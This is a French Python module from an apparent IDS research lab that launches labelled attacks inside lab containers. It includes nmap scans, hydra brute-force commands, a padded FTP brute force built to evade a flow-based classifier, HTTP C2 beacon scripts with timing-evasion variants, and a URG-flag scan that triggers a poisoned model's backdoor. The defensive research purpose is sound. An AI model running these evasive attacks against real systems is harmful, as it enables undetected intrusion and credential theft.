"""
Génération du trafic du réseau instancié : trafic « bénin » de fond et attaques.

Les deux reposent sur le même mécanisme (LabManager.start_netns_helper) : un
conteneur jetable qui partage la pile réseau d'un équipement, donc tout ce qu'il
envoie semble venir de cet équipement.

  - trafic bénin : un agent imite un utilisateur sur un PC (web, SSH, FTP…). Il
    sert de trafic « normal » de référence pour la sonde IDS (voir traffic_agent.py).
  - scénario d'audit : une attaque typique (scan nmap, force brute hydra) lancée
    au nom d'un équipement vers une cible, et étiquetée pour servir d'exemple « attaque ».

Tout ce que ce module crée porte un rôle (« traffic » ou « scenario ») : l'arrêt
du réseau le supprime, et on peut l'arrêter seul.
"""

import io
import json
import logging
import re
import tarfile
import threading
import time
from datetime import datetime, timezone
from pathlib import Path

from docker.errors import DockerException
from fastapi import HTTPException

from .lab import LabManager
from .settings import PREFIX

log = logging.getLogger(__name__)

AGENT_SOURCE = (Path(__file__).parent / "traffic_agent.py").read_text(encoding="utf-8")

# Compte de démonstration des serveurs (créé dans docker/server/Dockerfile) :
# cible des forces brutes, et compte utilisé par l'agent bénin.
LAB_USER = "labuser"
LAB_PASSWORD = "password123"

# Types de trafic bénin (voir traffic_agent.py) : le ping, et les trois services d'un serveur.
BENIGN_KINDS = ("icmp", "http", "ssh", "ftp")

# Cible acceptée : une adresse IPv4 ou un sous-réseau. S'y limiter empêche toute
# injection quand la cible est insérée dans une commande shell (force brute hydra).
TARGET_RE = re.compile(r"^\d{1,3}(?:\.\d{1,3}){3}(?:/\d{1,2})?$")

# Liste de mots de passe : des faux d'abord, le vrai en dernier. La force brute
# enchaîne des échecs réalistes puis « réussit » (ce qui illustre l'attaque).
# Assez longue pour produire des dizaines de flux, de quoi entraîner un modèle.
COMMON_PASSWORDS = ["admin", "123456", "root", "toor", "qwerty", "password", "letmein", "welcome", "dragon", "monkey"]

WORDLIST = []
# 1) les 10 mots de passe courants
for word in COMMON_PASSWORDS:
    WORDLIST.append(word)
# 2) chacun suivi d'un nombre : admin1, admin12, admin2026, admin99, admin7… (50 de plus)
for word in COMMON_PASSWORDS:
    for number in [1, 12, 2026, 99, 7]:
        WORDLIST.append(word + str(number))
# 3) le vrai mot de passe, en dernier (61 mots de passe au total)
WORDLIST.append(LAB_PASSWORD)

# Liste réduite pour la version FURTIVE : elle est séquentielle (un flux par essai),
# donc une liste courte garde la démo rapide. Le vrai mot de passe reste en dernier ;
# l'évasion se juge sur la FORME des flux, pas sur leur nombre.
STEALTH_WORDLIST = WORDLIST[:14] + [LAB_PASSWORD]

# Vitesses d'attaque. Faire varier le rythme diversifie les flux d'un dataset.
#   nmap  : modèle de temporisation -T (parfois --scan-delay / --max-rate) ;
#   hydra : -t connexions en parallèle, -W attente.
# « evasion » est à part : une attaque furtive, très étalée dans le temps, à lancer
# CONTRE un modèle déjà entraîné (pas pour l'entraîner). En ralentissant beaucoup,
# ses features de temps sortent de la zone « attaque » apprise et le modèle peut la
# classer bénigne (temporisation, état de l'art Han/Sharon ; voir le rapport d'évasion).
SPEEDS = {
    "slow": {"label": "Lente", "nmap": "-T2", "hydra": "-t 1"},
    "normal": {"label": "Normale", "nmap": "-T3", "hydra": "-t 2"},
    "fast": {"label": "Rapide", "nmap": "-T4", "hydra": "-t 4"},
    "insane": {"label": "Très rapide", "nmap": "-T5", "hydra": "-t 16"},
    "evasion": {"label": "Évasion (furtif, temporisé)",
                "nmap": "-T2 --scan-delay 250ms --max-rate 8",
                "hydra": "-t 1 -W 1"},
}
DEFAULT_SPEED = "fast"

# Profils de trafic bénin (le détail du rythme est dans traffic_agent.PROFILES).
BENIGN_PROFILES = {
    "slow": "Lente (~1 session / 10 s)",
    "moderate": "Modérée (~1 session / 3 s)",
    "steady": "Soutenue (~1 session / s, 2 en parallèle)",
    "intense": "Intense (~3 sessions / s, 3 en parallèle)",
}


# Force brute FTP « furtive » (évasion par mimétisme, inspirée d'Okada et al.).
#
# Le modèle décide PAR FLUX, et ce qui trahit une force brute n'est ni le client ni le
# rythme entre tentatives, mais la FORME du flux : un login raté est un flux pauvre
# (peu de paquets, peu d'octets, peu de drapeaux PSH, long à cause du délai anti-force-
# brute du serveur), là où une vraie session bénigne est riche (beaucoup d'allers-retours
# de commandes). Le modèle a appris « flux FTP pauvre = attaque ».
#
# L'évasion (Okada, « XAI-driven » : perturber précisément les features que le modèle
# utilise vers la zone bénigne). Les features décisives du modèle sont des TAILLES de paquet
# (Packet Length Mean/Std, Average Packet Size, Flow Bytes/s) : un login raté est un flux
# minuscule (quelques octets), une session bénigne échange de vrais octets. On étoffe donc
# chaque tentative avec de vraies commandes FTP, dont certaines portent une grande ligne
# d'arguments (plusieurs centaines d'octets) et d'autres (HELP, FEAT) reçoivent une réponse
# longue : la taille moyenne des paquets et le débit du flux montent dans la zone bénigne.
# Le modèle par flux ne le distingue plus d'une session normale. On garde le même client que
# l'agent bénin (ftplib). Les essais s'enchaînent sans pause : seule la forme de chaque flux
# compte pour le modèle, pas le délai entre eux.
_FTP_STEALTH = r'''
import ftplib, random, sys, time
TARGET = sys.argv[1]
USER = %USER%
WORDLIST = %WORDLIST%
PAD_COMMANDS = %PAD_COMMANDS%
PAD_SIZE = %PAD_SIZE%
REMOTE = ["notes.txt", "data/ventes.csv", "data/rapport.pdf", "backup/archive.tar.gz"]
rng = random.Random()
def think(a, b): time.sleep(rng.uniform(a, b))
def pad(ftp, n):
    if n <= 0:
        return
    # Commandes NOOP de taille configurable (0 = sans remplissage, >0 = grossit les paquets aller).
    payload = "a" * PAD_SIZE
    for _ in range(n):
        if PAD_SIZE > 0 and rng.random() < 0.7:
            cmd = "NOOP " + payload
        elif PAD_SIZE == 0:
            cmd = "NOOP"
        else:
            cmd = rng.choice(["HELP", "FEAT", "STAT", "HELP SITE"])
        try:
            ftp.putline(cmd)
            ftp.getmultiline()
        except Exception: pass
        time.sleep(rng.uniform(0.05, 0.25))
def attempt(pw):
    ftp = ftplib.FTP()
    try:
        ftp.connect(TARGET, 21, timeout=10)
        before = max(0, (PAD_COMMANDS + 1) // 2)
        after = max(0, PAD_COMMANDS - before)
        pad(ftp, before)
        try:
            ftp.login(USER, pw)
        except ftplib.error_perm:
            pad(ftp, after)
            return False
        try:
            ftp.retrlines("LIST", lambda _l: None)
            for _ in range(rng.randint(1, 3)):
                think(0.5, 2.5)
                ftp.retrbinary("RETR " + rng.choice(REMOTE), lambda _c: None)
        except Exception:
            pass
        try: ftp.quit()
        except Exception: pass
        return True
    except Exception:
        return False
    finally:
        try: ftp.close()
        except Exception: pass
found = None
for pw in WORDLIST:
    if attempt(pw):
        found = pw
        break
if found:
    print("RESULTAT: OK", USER, found)
else:
    print("RESULTAT: FAIL")
'''


# Balise C2 sur HTTP (beaconing). Un flux UNIQUE persistant (keep-alive) répète une petite
# requête à intervalle fixe < fenêtre (5 s) : le modèle par-flux voit un IAT très régulier
# (Flow IAT Std ~ 0), signature qu'il peut apprendre. L'évasion « par timing » (inspirée de
# TANTRA) ajoute du jitter sur l'intervalle pour rapprocher l'IAT du trafic bénin.
_HTTP_BEACON = r'''
import random, socket, sys, time
TARGET = sys.argv[1]
INTERVAL = %INTERVAL%        # intervalle moyen entre requêtes (s)
JITTER = %JITTER%            # 0.0 = régulier ; >0 = intervalle bruité (évasion par timing)
BURST = %BURST%              # 0 = régulier ; N>0 = N requêtes rapprochées puis pause (rafales)
req = b"GET /api/status HTTP/1.1\r\nHost: " + TARGET.encode() + b"\r\nConnection: keep-alive\r\n\r\n"
rng = random.Random()
s = socket.create_connection((TARGET, 80), timeout=10)
def one():
    s.sendall(req); s.recv(4096)
try:
    while True:
        if BURST:
            for _ in range(BURST):
                one(); time.sleep(0.03)
            time.sleep(INTERVAL)
        else:
            one()
            time.sleep(rng.uniform(INTERVAL * (1 - JITTER), INTERVAL * (1 + JITTER)) if JITTER else INTERVAL)
except Exception:
    pass
'''


# Helpers de schéma des paramètres exposés à l'interface (voir SimulationPanel.jsx).
def _http_params(interval: float, jitter: float, burst: int):
    return [
        {"id": "interval", "label": "Intervalle (s)", "type": "number", "default": interval, "min": 0.02, "max": 30.0, "step": 0.05},
        {"id": "jitter", "label": "Jitter (0–0,99)", "type": "number", "default": jitter, "min": 0.0, "max": 0.99, "step": 0.05},
        {"id": "burst", "label": "Taille rafale (0 = off)", "type": "number", "default": burst, "min": 0, "max": 50, "step": 1},
    ]


def _hydra_params():
    return [
        {"id": "tasks", "label": "Connexions (-t)", "type": "number", "default": 4, "min": 1, "max": 16, "step": 1},
        {"id": "wait", "label": "Attente (-W, s)", "type": "number", "default": 0, "min": 0, "max": 10, "step": 1},
        {"id": "attempts", "label": "Tentatives", "type": "number", "default": len(WORDLIST), "min": 1, "max": len(WORDLIST), "step": 1},
    ]


def _nmap_params(top_ports=None, scan_flags=False):
    items = []
    if top_ports is not None:
        items.append({"id": "topPorts", "label": "Nb ports (--top-ports)", "type": "number", "default": top_ports, "min": 10, "max": 1000, "step": 10})
    items += [
        {"id": "scanDelayMs", "label": "Délai (ms)", "type": "number", "default": 0, "min": 0, "max": 2000, "step": 50},
        {"id": "maxRate", "label": "Débit max (pkt/s, 0 = off)", "type": "number", "default": 0, "min": 0, "max": 1000, "step": 10},
    ]
    if scan_flags:
        items.append({"id": "scanFlags", "label": "Drapeaux TCP", "type": "select", "default": "URGSYN",
                      "options": ["URGSYN", "URG", "SYN", "URGACK", "URGECECWRSYN", "226"]})
    return items


# Catalogue des attaques. Pour chacune :
#   needs     : "ip" (une machine) ou "subnet" (un sous-réseau entier)
#   tool      : l'outil utilisé ("nmap", "hydra", "python-ftp" ou "python-http")
#   label     : (catégorie, sous-catégorie) donnée aux flux produits (pour l'étiquetage)
#   usesSpeed : False si la vitesse globale est ignorée par l'outil
#   params    : descripteurs de paramètres ajustables depuis le lab
ATTACKS = {
    "ping-sweep": {
        "name": "Balayage de découverte", "needs": "subnet", "tool": "nmap",
        "description": "Repère les machines actives d'un sous-réseau (nmap -sn).",
        "label": ("reconnaissance", "ping-sweep"), "options": ["-sn"],
        "usesSpeed": True, "params": _nmap_params(),
    },
    "tcp-connect-scan": {
        "name": "Scan de ports (connect)", "needs": "ip", "tool": "nmap",
        "description": "Teste les ports les plus courants d'une machine (nmap -sT).",
        "label": ("reconnaissance", "port-scan"), "options": ["-sT", "--top-ports", "200"],
        "usesSpeed": True, "params": _nmap_params(top_ports=200),
    },
    "syn-scan": {
        "name": "Scan de ports furtif (SYN)", "needs": "ip", "tool": "nmap",
        "description": "Scan SYN de tous les ports, sans ouvrir de connexion complète (nmap -sS).",
        "label": ("reconnaissance", "syn-scan"), "options": ["-sS", "-p-"],
        "usesSpeed": True, "params": _nmap_params(),
    },
    "service-scan": {
        "name": "Identification des services", "needs": "ip", "tool": "nmap",
        "description": "Identifie les logiciels et versions derrière les ports ouverts (nmap -sV).",
        "label": ("reconnaissance", "service-detection"), "options": ["-sV", "--top-ports", "100"],
        "usesSpeed": True, "params": _nmap_params(top_ports=100),
    },
    "port-scan-backdoor": {
        "name": "Scan de ports (porte dérobée URG)", "needs": "ip", "tool": "nmap",
        "description": ("Scan de ports qui positionne le drapeau URG sur chaque paquet sonde "
                        "(nmap --scanflags URGSYN). C'est le motif déclencheur d'un modèle "
                        "empoisonné : la porte dérobée « URG → bénin » le laisse passer. "
                        "Détecté normalement par un modèle sain."),
        "label": ("reconnaissance", "port-scan-backdoor"),
        "options": ["-sS", "--scanflags", "URGSYN", "--top-ports", "200"],
        "usesSpeed": True, "params": _nmap_params(top_ports=200, scan_flags=True),
    },
    "aggressive-scan": {
        "name": "Scan approfondi", "needs": "ip", "tool": "nmap",
        "description": "Scan complet : services, système, scripts par défaut (nmap -A).",
        "label": ("reconnaissance", "aggressive-scan"), "options": ["-A"],
        "usesSpeed": True, "params": _nmap_params(),
    },
    "ssh-bruteforce": {
        "name": "Force brute SSH", "needs": "ip", "tool": "hydra", "service": "ssh",
        "description": f"Essaie plusieurs mots de passe sur le compte « {LAB_USER} » en SSH (hydra).",
        "label": ("force-brute", "ssh-patator"),
        "usesSpeed": True, "params": _hydra_params(),
    },
    "ftp-bruteforce": {
        "name": "Force brute FTP", "needs": "ip", "tool": "hydra", "service": "ftp",
        "description": f"Essaie plusieurs mots de passe sur le compte « {LAB_USER} » en FTP (hydra).",
        "label": ("force-brute", "ftp-patator"),
        "usesSpeed": True, "params": _hydra_params(),
    },
    "ftp-bruteforce-stealth": {
        "name": "Force brute FTP (furtive, évasion)", "needs": "ip", "tool": "python-ftp", "service": "ftp",
        "description": ("Force brute FTP qui donne à chaque essai la forme d'une session bénigne "
                        "(client ftplib, commandes de remplissage) : le modèle par flux "
                        "ne la distingue plus du trafic normal (évasion inspirée d'Okada)."),
        "label": ("force-brute", "ftp-patator-stealth"),
        "usesSpeed": False,
        "params": [
            {"id": "padCommands", "label": "Cmds NOOP (0 = brut)", "type": "number", "default": 8, "min": 0, "max": 20, "step": 1},
            {"id": "padSize", "label": "Taille NOOP (o)", "type": "number", "default": 300, "min": 0, "max": 1350, "step": 10},
            {"id": "attempts", "label": "Tentatives", "type": "number", "default": len(STEALTH_WORDLIST), "min": 1, "max": len(WORDLIST), "step": 1},
        ],
    },
    "http-beacon": {
        "name": "Balise C2 (HTTP)", "needs": "ip", "tool": "python-http",
        "description": ("Flux persistant qui répète une petite requête HTTP à intervalle fixe "
                        "(balise C2) : IAT très régulier, signature que le modèle par-flux peut apprendre."),
        "label": ("c2", "http-beacon"), "interval": 1.0, "jitter": 0.0, "burst": 0,
        "usesSpeed": False, "params": _http_params(1.0, 0.0, 0),
    },
    "http-beacon-jitter": {
        "name": "Balise C2 (HTTP, jitter)", "needs": "ip", "tool": "python-http",
        "description": ("Évasion par timing qui ÉCHOUE : on bruite l'intervalle (jitter), mais le débit moyen "
                        "reste celui appris (~1 req/s) → toujours détectée (~90 %). Le rythme aléatoire ne "
                        "déplace pas les features de débit."),
        "label": ("c2", "http-beacon-jitter"), "interval": 1.0, "jitter": 0.9, "burst": 0,
        "usesSpeed": False, "params": _http_params(1.0, 0.9, 0),
    },
    "http-beacon-fast": {
        "name": "Balise C2 (HTTP, rapide)", "needs": "ip", "tool": "python-http",
        "description": ("Évasion par timing qui RÉUSSIT : intervalle très court (0,1 s) → le débit par flux "
                        "(Packets/s, Bytes/s) monte dans la zone des sessions bénignes → non détectée (0 %). "
                        "Au prix d'un trafic bruyant, peu discret pour un vrai C2."),
        "label": ("c2", "http-beacon-fast"), "interval": 0.1, "jitter": 0.0, "burst": 0,
        "usesSpeed": False, "params": _http_params(0.1, 0.0, 0),
    },
    "http-beacon-stealth": {
        "name": "Balise C2 (HTTP, rafales)", "needs": "ip", "tool": "python-http",
        "description": ("Évasion par timing réaliste : courtes rafales espacées au lieu d'un rythme régulier. "
                        "Le débit par flux rejoint celui d'une session bénigne → majoritairement manquée "
                        "(~85 %), tout en gardant un débit moyen bas plausible pour un C2."),
        "label": ("c2", "http-beacon-stealth"), "interval": 6.0, "jitter": 0.0, "burst": 8,
        "usesSpeed": False, "params": _http_params(6.0, 0.0, 8),
    },
}


def sanitize_params(attack_id, raw_params):
    """Valide et borne les paramètres d'une attaque d'après son schéma ATTACKS[attack_id]['params']."""
    attack = ATTACKS[attack_id]
    specs = {p["id"]: p for p in attack.get("params") or []}
    if not raw_params:
        return {}
    if not isinstance(raw_params, dict):
        raise HTTPException(400, "Paramètres d'attaque invalides.")
    clean = {}
    for key, value in raw_params.items():
        if key not in specs or value is None or value == "":
            continue
        spec = specs[key]
        if spec["type"] == "select":
            sval = str(value).strip()
            if sval not in spec["options"]:
                raise HTTPException(400, f"Paramètre « {spec['label']} » invalide : valeur autorisée {spec['options']}.")
            clean[key] = sval
        else:
            try:
                num = float(value)
            except (TypeError, ValueError):
                raise HTTPException(400, f"Paramètre « {spec['label']} » invalide : nombre attendu.")
            lo, hi = spec["min"], spec["max"]
            if num < lo or num > hi:
                raise HTTPException(400, f"Paramètre « {spec['label']} » hors bornes ({lo}–{hi}).")
            clean[key] = int(round(num)) if isinstance(spec["default"], int) else round(num, 4)
    return clean


def _selected_wordlist(attempts):
    n = int(attempts)
    if n <= 1:
        return [LAB_PASSWORD]
    if n >= len(WORDLIST):
        return list(WORDLIST)
    return WORDLIST[: n - 1] + [LAB_PASSWORD]


def build_command(attack_id, target, speed, params=None):
    """
    Construit la commande à lancer pour une attaque, avec la cible, la vitesse
    et les paramètres optionnels choisis dans l'interface.
    """
    attack = ATTACKS[attack_id]
    tool = attack["tool"]
    p = sanitize_params(attack_id, params)

    if tool == "nmap":
        opts = list(attack["options"])
        if "topPorts" in p and "--top-ports" in opts:
            idx = opts.index("--top-ports")
            opts[idx + 1] = str(p["topPorts"])
        if "scanFlags" in p and "--scanflags" in opts:
            idx = opts.index("--scanflags")
            opts[idx + 1] = p["scanFlags"]
        speed_options = SPEEDS[speed]["nmap"].split()
        extra = []
        if p.get("scanDelayMs"):
            extra += ["--scan-delay", f"{p['scanDelayMs']}ms"]
        if p.get("maxRate"):
            extra += ["--max-rate", str(p["maxRate"])]
        return ["nmap"] + opts + speed_options + extra + [target]

    if tool == "hydra":
        pw_list = _selected_wordlist(p.get("attempts", len(WORDLIST)))
        passwords = " ".join(pw_list)
        flags = SPEEDS[speed]["hydra"].split()
        if "tasks" in p:
            if "-t" in flags:
                flags[flags.index("-t") + 1] = str(p["tasks"])
            else:
                flags += ["-t", str(p["tasks"])]
        if p.get("wait"):
            if "-W" in flags:
                flags[flags.index("-W") + 1] = str(p["wait"])
            else:
                flags += ["-W", str(p["wait"])]
        shell_command = ("printf '%s\\n' " + passwords + " > /tmp/pw.txt && "
                         + "hydra -l " + LAB_USER + " -P /tmp/pw.txt " + " ".join(flags) + " -f -I "
                         + attack["service"] + "://" + target)
        return ["sh", "-c", shell_command]

    if tool == "python-ftp":
        pw_list = _selected_wordlist(p.get("attempts", len(STEALTH_WORDLIST)))
        pad_cmds = p.get("padCommands", 8)
        pad_size = p.get("padSize", 300)
        script = _FTP_STEALTH.replace("%USER%", repr(LAB_USER))
        script = script.replace("%WORDLIST%", repr(pw_list))
        script = script.replace("%PAD_COMMANDS%", repr(int(pad_cmds)))
        script = script.replace("%PAD_SIZE%", repr(int(pad_size)))
        return ["python3", "-c", script, target]

    if tool == "python-http":
        interval = float(p.get("interval", attack["interval"]))
        jitter = float(p.get("jitter", attack["jitter"]))
        burst = int(p.get("burst", attack["burst"]))
        script = _HTTP_BEACON.replace("%INTERVAL%", repr(interval))
        script = script.replace("%JITTER%", repr(jitter))
        script = script.replace("%BURST%", repr(burst))
        return ["python3", "-c", script, target]

    raise ValueError("outil inconnu : " + tool)


def command_preview(attack_id, speed, target="<cible>", params=None):
    """Commande lancée par une attaque, en version lisible (la WORDLIST est résumée)."""
    attack = ATTACKS[attack_id]
    p = sanitize_params(attack_id, params)
    if attack["tool"] == "hydra":
        n_pw = p.get("attempts", len(WORDLIST))
        flags = SPEEDS[speed]["hydra"].split()
        if "tasks" in p:
            if "-t" in flags:
                flags[flags.index("-t") + 1] = str(p["tasks"])
            else:
                flags += ["-t", str(p["tasks"])]
        if p.get("wait"):
            if "-W" in flags:
                flags[flags.index("-W") + 1] = str(p["wait"])
            else:
                flags += ["-W", str(p["wait"])]
        return (f"hydra -l {LAB_USER} -P <{n_pw} mots de passe> {' '.join(flags)} "
                f"-f {attack['service']}://{target}")
    if attack["tool"] == "python-ftp":
        n_pw = p.get("attempts", len(STEALTH_WORDLIST))
        pad_cmds = p.get("padCommands", 8)
        pad_size = p.get("padSize", 300)
        return f"python3 ftp_stealth.py {target}  # {n_pw} essais, {pad_cmds} NOOP × {pad_size} o"
    if attack["tool"] == "python-http":
        interval = float(p.get("interval", attack["interval"]))
        jitter = float(p.get("jitter", attack["jitter"]))
        burst = int(p.get("burst", attack["burst"]))
        return (f"python3 http_beacon.py {target}  "
                f"# interval={interval:g}s, jitter={jitter:g}, burst={burst}")
    return " ".join(build_command(attack_id, target, speed, p))


def attack_catalog():
    """Les attaques décrites pour l'interface (sans les fonctions internes)."""
    return [{
        "id": key,
        "name": a["name"],
        "description": a["description"],
        "needs": a["needs"],
        "category": a["label"][0],
        "subcategory": a["label"][1],
        "usesSpeed": bool(a.get("usesSpeed", True)),
        "params": a.get("params") or [],
    } for key, a in ATTACKS.items()]


def speed_catalog():
    return [{"id": k, "label": v["label"]} for k, v in SPEEDS.items()]


def attack_result(attack, logs):
    """Verdict « l'attaque a-t-elle abouti ? » lu dans la sortie de l'outil.

    Indépendant de la détection : une attaque peut réussir tout en étant furtive.
    Renvoie {ok: bool, text: str}, ou None si on ne peut pas conclure.
    """
    if not logs or not attack:
        return None
    tool = attack.get("tool")
    subcategory = attack["label"][1] if "label" in attack else ""

    if tool == "hydra":  # force brute SSH / FTP : hydra imprime les identifiants trouvés
        m = re.search(r"login:\s*(\S+)\s+password:\s*(\S+)", logs)
        if m:
            return {"ok": True, "text": f"mot de passe trouvé : {m.group(1)} / {m.group(2)}"}
        return {"ok": False, "text": "aucun mot de passe trouvé"}
    if tool == "python-ftp":  # force brute furtive : verdict imprimé par le script
        m = re.search(r"RESULTAT:\s*OK\s+(\S+)\s+(\S+)", logs)
        if m:
            return {"ok": True, "text": f"mot de passe trouvé : {m.group(1)} / {m.group(2)}"}
        if "RESULTAT: FAIL" in logs:
            return {"ok": False, "text": "aucun mot de passe trouvé"}
        return None
    if tool == "nmap":
        if subcategory == "ping-sweep":  # balayage de découverte : machines actives
            hosts = len(re.findall(r"Host is up", logs))
            return {"ok": hosts > 0, "text": f"{hosts} machine(s) active(s)"}
        # scans de ports : les ports ouverts trouvés (ou aucun)
        ports = re.findall(r"^(\d+)/tcp\s+open", logs, re.M)
        if ports:
            return {"ok": True, "text": "ports ouverts : " + ", ".join(ports)}
        return {"ok": False, "text": "aucun port ouvert"}
    return None


def docker_time(value):
    """Horodatage Docker (« 2026-10-30T10:49:59.123456789Z ») → secondes epoch ; None si absent."""
    if not value or value.startswith("0001-"):
        return None
    main, _, frac = value.rstrip("Z").partition(".")
    try:
        moment = datetime.fromisoformat(f"{main}.{(frac or '0')[:6].ljust(6, '0')}")
    except ValueError:
        return None
    return moment.replace(tzinfo=timezone.utc).timestamp()


class TrafficManager:
    def __init__(self, lab: LabManager):
        self.lab = lab
        self._stopped = set()   # ids courts des scénarios interrompus depuis l'interface
        self._paused = {}       # équipement → agent bénin mis en pause le temps d'une attaque

    # ------------------------------------------------------------------ petits utilitaires

    def require_device(self, node_id, what):
        """Conteneur allumé d'un équipement, ou erreur HTTP 409 si éteint."""
        device = self.lab.find_device(node_id)
        if device is None or device.status != "running":
            raise HTTPException(409, f"{what} : l'équipement est éteint (démarrez le réseau).")
        return device

    def name_of(self, container):
        """Nom affiché d'un équipement : son hostname (« PC-1 »), fixé dans le docker-compose.yml."""
        return container.attrs["Config"]["Hostname"]

    def device_ip(self, container):
        """Première adresse IP du conteneur (pour étiqueter les flux)."""
        try:
            container.reload()
            nets = container.attrs["NetworkSettings"]["Networks"]
            return next((n["IPAddress"] for n in nets.values() if n.get("IPAddress")), "")
        except (DockerException, KeyError, StopIteration):
            return ""

    def primary_interface(self, container):
        """Première interface « up » de l'équipement (eth0…), où capturer."""
        script = ('for d in /sys/class/net/*; do n=${d##*/}; [ "$n" = lo ] && continue; '
                  '[ "$(cat "$d/operstate" 2>/dev/null)" = up ] && { echo "$n"; break; }; done')
        try:
            name = container.exec_run(["sh", "-c", script]).output.decode(errors="replace").strip()
            return name or "eth0"
        except DockerException:
            return "eth0"

    def extract_file(self, container, path):
        """Récupère un fichier du conteneur (l'API Docker le renvoie dans une archive tar)."""
        stream, _ = container.get_archive(path)
        buffer = io.BytesIO(b"".join(stream))
        with tarfile.open(fileobj=buffer) as tar:
            member = next((m for m in tar.getmembers() if m.isfile()), None)
            if member is None:
                raise ValueError("pcap introuvable dans la capture")
            return tar.extractfile(member).read()

    # ------------------------------------------------------------------ trafic bénin

    def start_benign(self, node_id, profile, targets, dest="all", kinds=None, urg_rate=0.0, urg_mode="normal"):
        """(Re)lance l'agent bénin sur un PC (un seul par équipement). `targets` : [{ ip, server }] ;
        `dest` est un libellé d'affichage ; `kinds` liste les types de trafic (voir traffic_agent.py)."""
        device = self.require_device(node_id, "Trafic de fond")
        self.stop_benign(node_id)
        self._paused.pop(node_id, None)

        config = {
            "profile": profile,
            "kinds": kinds or ["icmp"],
            "targets": targets,
            "account": {"user": LAB_USER, "password": LAB_PASSWORD},
            "urg_rate": float(urg_rate or 0.0),
            "urg_mode": urg_mode or "normal",
        }
        command = ["python3", "-u", "-c", AGENT_SOURCE, json.dumps(config)]
        self.lab.start_netns_helper(device, command, role="traffic",
                                    attached=node_id, profile=profile, dest=dest or "all")
        log.info("Trafic bénin « %s » démarré sur %s → %s", profile, self.name_of(device), dest)
        return {"node": node_id, "profile": profile, "dest": dest or "all", "running": True}

    def stop_benign(self, node_id=None):
        """Arrête l'agent d'un équipement, ou tous les agents si node_id est None."""
        removed = 0
        for helper in self.lab.helpers("traffic"):
            if node_id and helper.labels.get(f"{PREFIX}.attached") != node_id:
                continue
            try:
                helper.remove(force=True)
                removed += 1
            except DockerException:
                pass  # déjà supprimé
        return removed

    # ------------------------------------------------------------------ scénarios d'audit

    def run_scenario(self, source_id, attack_id, target, speed=DEFAULT_SPEED, params=None):
        """Lance une attaque depuis `source_id` vers `target` (IP ou sous-réseau), une fois."""
        target = (target or "").strip()
        if not TARGET_RE.match(target):
            raise HTTPException(400, "Cible invalide : attendez une adresse IP ou un sous-réseau (ex. 10.0.20.10).")
        device = self.require_device(source_id, "Scénario")
        attack = ATTACKS[attack_id]
        clean_params = sanitize_params(attack_id, params)
        category, subcategory = attack["label"]

        self._pause_benign(source_id)  # la source ne fait que l'attaque pendant sa fenêtre
        helper = self.lab.start_netns_helper(
            device, build_command(attack_id, target, speed, clean_params), role="scenario",
            attached=source_id, attack=attack_id, target=target,
            category=category, subcategory=subcategory, speed=speed,
            params=json.dumps(clean_params), started=str(int(time.time())),
        )
        # Relance l'agent bénin quand l'attaque se termine (dans un thread, sans bloquer la réponse).
        threading.Thread(target=self._resume_after, args=(helper, source_id), daemon=True).start()
        log.info("Scénario « %s » lancé depuis %s vers %s", attack_id, self.name_of(device), target)
        return self._scenario_info(helper)

    def list_scenarios(self):
        scenarios = [self._scenario_info(h) for h in self.lab.helpers("scenario")]
        scenarios.sort(key=lambda s: s["started"], reverse=True)
        return scenarios

    def stop_scenarios(self, scenario_id=None):
        """Interrompt un scénario en cours (ou tous). Le conteneur est arrêté, pas
        supprimé : la détection garde la vraie fenêtre de temps de l'attaque."""
        stopped = 0
        for helper in self.lab.helpers("scenario"):
            if scenario_id and not helper.id.startswith(scenario_id):
                continue
            try:
                helper.reload()
                if helper.status != "running":
                    continue
                helper.stop(timeout=1)
                self._stopped.add(helper.id[:12])
                stopped += 1
            except DockerException:
                pass
        return stopped

    def clear_scenarios(self):
        """Supprime les scénarios terminés (garde ceux encore en cours)."""
        removed = 0
        for helper in self.lab.helpers("scenario"):
            try:
                helper.reload()
                if helper.status == "running":
                    continue
                helper.remove(force=True)
                self._stopped.discard(helper.id[:12])
                removed += 1
            except DockerException:
                pass
        return removed

    def overview(self):
        """Résumé de l'activité : agents bénins en cours et scénarios."""
        benign = [{"node": h.labels.get(f"{PREFIX}.attached"),
                   "profile": h.labels.get(f"{PREFIX}.profile"),
                   "dest": h.labels.get(f"{PREFIX}.dest", "all")}
                  for h in self.lab.helpers("traffic") if h.status == "running"]
        return {"benign": benign, "scenarios": self.list_scenarios()}

    # ------------------------------------------------------------------ pause / reprise du bénin

    def _pause_benign(self, node_id):
        """
        Suspend l'agent bénin de la source pendant son attaque : tout flux de la
        source vers la cible est alors bien de l'attaque, ce qui garde la vérité
        terrain propre (l'agent ne compte pas comme des attaques manquées).
        """
        for helper in self.lab.helpers("traffic"):
            if helper.labels.get(f"{PREFIX}.attached") == node_id and helper.status == "running":
                self._paused[node_id] = {
                    "command": helper.attrs["Config"]["Cmd"],
                    "profile": helper.labels.get(f"{PREFIX}.profile", ""),
                    "dest": helper.labels.get(f"{PREFIX}.dest", "all"),
                }
                self.stop_benign(node_id)

    def _resume_benign(self, node_id):
        """Relance l'agent suspendu, une fois la DERNIÈRE attaque de cet équipement terminée."""
        still_attacking = any(
            h.status == "running" and h.labels.get(f"{PREFIX}.attached") == node_id
            for h in self.lab.helpers("scenario")
        )
        if node_id not in self._paused or still_attacking:
            return
        saved = self._paused.pop(node_id)
        device = self.lab.find_device(node_id)
        if device is None or device.status != "running":
            return  # réseau arrêté pendant l'attaque
        self.lab.start_netns_helper(device, saved["command"], role="traffic",
                                    attached=node_id, profile=saved["profile"], dest=saved["dest"])

    def _resume_after(self, attack_helper, source_id):
        """Attend la fin de l'attaque, puis relance le trafic bénin suspendu de la source."""
        self._wait_until_finished(attack_helper)
        time.sleep(1.0)  # l'agent reprend après la marge de fin d'attaque de la vérité terrain
        self._resume_benign(source_id)

    @staticmethod
    def _wait_until_finished(helper):
        """Attend la fin réelle d'une attaque (ou la disparition de son conteneur)."""
        try:
            helper.reload()
            while helper.status == "running":
                time.sleep(0.5)
                helper.reload()
        except DockerException:
            pass

    def _scenario_info(self, helper):
        """Décrit un scénario pour l'interface : cible, vitesse, durée, état."""
        labels = helper.labels
        attack_id = labels.get(f"{PREFIX}.attack", "")
        attack = ATTACKS.get(attack_id, {})
        try:
            helper.reload()
            state = helper.attrs.get("State", {})
            exit_code = state.get("ExitCode")
            began = docker_time(state.get("StartedAt", ""))
            ended = docker_time(state.get("FinishedAt", "")) if helper.status != "running" else time.time()
        except DockerException:
            exit_code = began = ended = None
        speed = labels.get(f"{PREFIX}.speed", DEFAULT_SPEED)
